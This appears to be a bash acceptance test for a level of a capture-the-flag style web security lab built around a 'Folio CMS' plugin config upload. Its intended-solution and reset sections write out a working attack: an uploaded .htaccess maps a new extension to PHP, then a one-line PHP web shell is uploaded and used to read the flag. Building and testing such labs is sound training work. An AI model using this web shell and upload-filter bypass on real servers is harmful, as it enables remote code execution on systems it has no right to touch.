#!/usr/bin/env bash
# 第 03 关验收：正常业务 / 预期解 / 反例 / 无剧透 / 重置
set -euo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8083

echo "== 第 03 关 · Folio CMS 插件配置 =="
lab_down; lab_up; lab_wait /healthz.php

printf '\n[1] 正常业务\n'
code=$(curl -sS -o /dev/null -w '%{http_code}' -F "plugin=seo-toolkit" -F "config=@$HERE/src/seed/settings.json;filename=settings.json" "$BASE/upload.php" || true)
assert_eq "$code" "302" "合法 JSON 配置上传返回 302"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "plugin=seo-toolkit" -F "config=@$HERE/src/seed/settings.json;filename=settings.json" "$BASE/upload.php" || true)
assert_contains "$redir" "saved=settings.json" "上传后跳回插件页并带保存提示"
page=$(curl -sS "$BASE/plugin.php?id=seo-toolkit")
assert_contains "$page" "settings.json" "资源列表出现新配置"
assert_contains "$(curl -sS "$BASE/index.php")" "SEO Toolkit" "插件列表保留业务模块"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/plugins/seo-toolkit/assets/settings.json")" "200" "配置文件可直接查看"

printf '\n[2] 预期解\n'
cat > "$TMP/htaccess" <<'HT'
AddType application/x-httpd-php .lol
HT
cat > "$TMP/theme.lol" <<'PHP'
<?php echo "RCE:" . shell_exec($_REQUEST['c'] ?? 'id'); ?>
PHP
code=$(curl -sS -o /dev/null -w '%{http_code}' -F "plugin=seo-toolkit" -F "config=@$TMP/htaccess;filename=.htaccess" "$BASE/upload.php" || true)
assert_eq "$code" "302" "配置目录接受资源规则文件"
code=$(curl -sS -o /dev/null -w '%{http_code}' -F "plugin=seo-toolkit" -F "config=@$TMP/theme.lol;filename=theme.lol" "$BASE/upload.php" || true)
assert_eq "$code" "302" "资源文件以 .lol 命名被接受"
out=$(curl -sS "$BASE/plugins/seo-toolkit/assets/theme.lol?c=cat%20/flag" || true)
assert_contains "$out" "$FLAG" "同目录新扩展名被解释执行并读到 flag"

printf '\n[3] 反例\n'
code=$(curl -sS -o /dev/null -w '%{http_code}' -F "plugin=seo-toolkit" -F "config=@$TMP/theme.lol;filename=blocked.php" "$BASE/upload.php" || true)
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "plugin=seo-toolkit" -F "config=@$TMP/theme.lol;filename=blocked.php" "$BASE/upload.php" || true)
assert_eq "$code" "302" "脚本扩展名被拒并跳回"
assert_contains "$redir" "error=type" "拒绝文案指向类型不受支持"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/plugins/seo-toolkit/assets/blocked.php")" "404" "被拒绝的文件没有落盘"
assert_not_contains "$(curl -sS "$BASE/plugin.php?id=seo-toolkit&error=type")" "PHP" "错误提示不提处理器"

printf '\n[4] 无剧透\n'
lab_spoiler / /index.php '/plugin.php?id=seo-toolkit' /_folio/assets/admin.js

printf '\n[5] 重置\n'
lab_reset; lab_wait /healthz.php
curl -sS -o /dev/null -F "plugin=seo-toolkit" -F "config=@$TMP/htaccess;filename=.htaccess" "$BASE/upload.php"
curl -sS -o /dev/null -F "plugin=seo-toolkit" -F "config=@$TMP/theme.lol;filename=theme2.lol" "$BASE/upload.php"
out=$(curl -sS "$BASE/plugins/seo-toolkit/assets/theme2.lol?c=cat%20/flag" || true)
assert_contains "$out" "$FLAG" "重置后同一路径仍然成立"

lab_finish
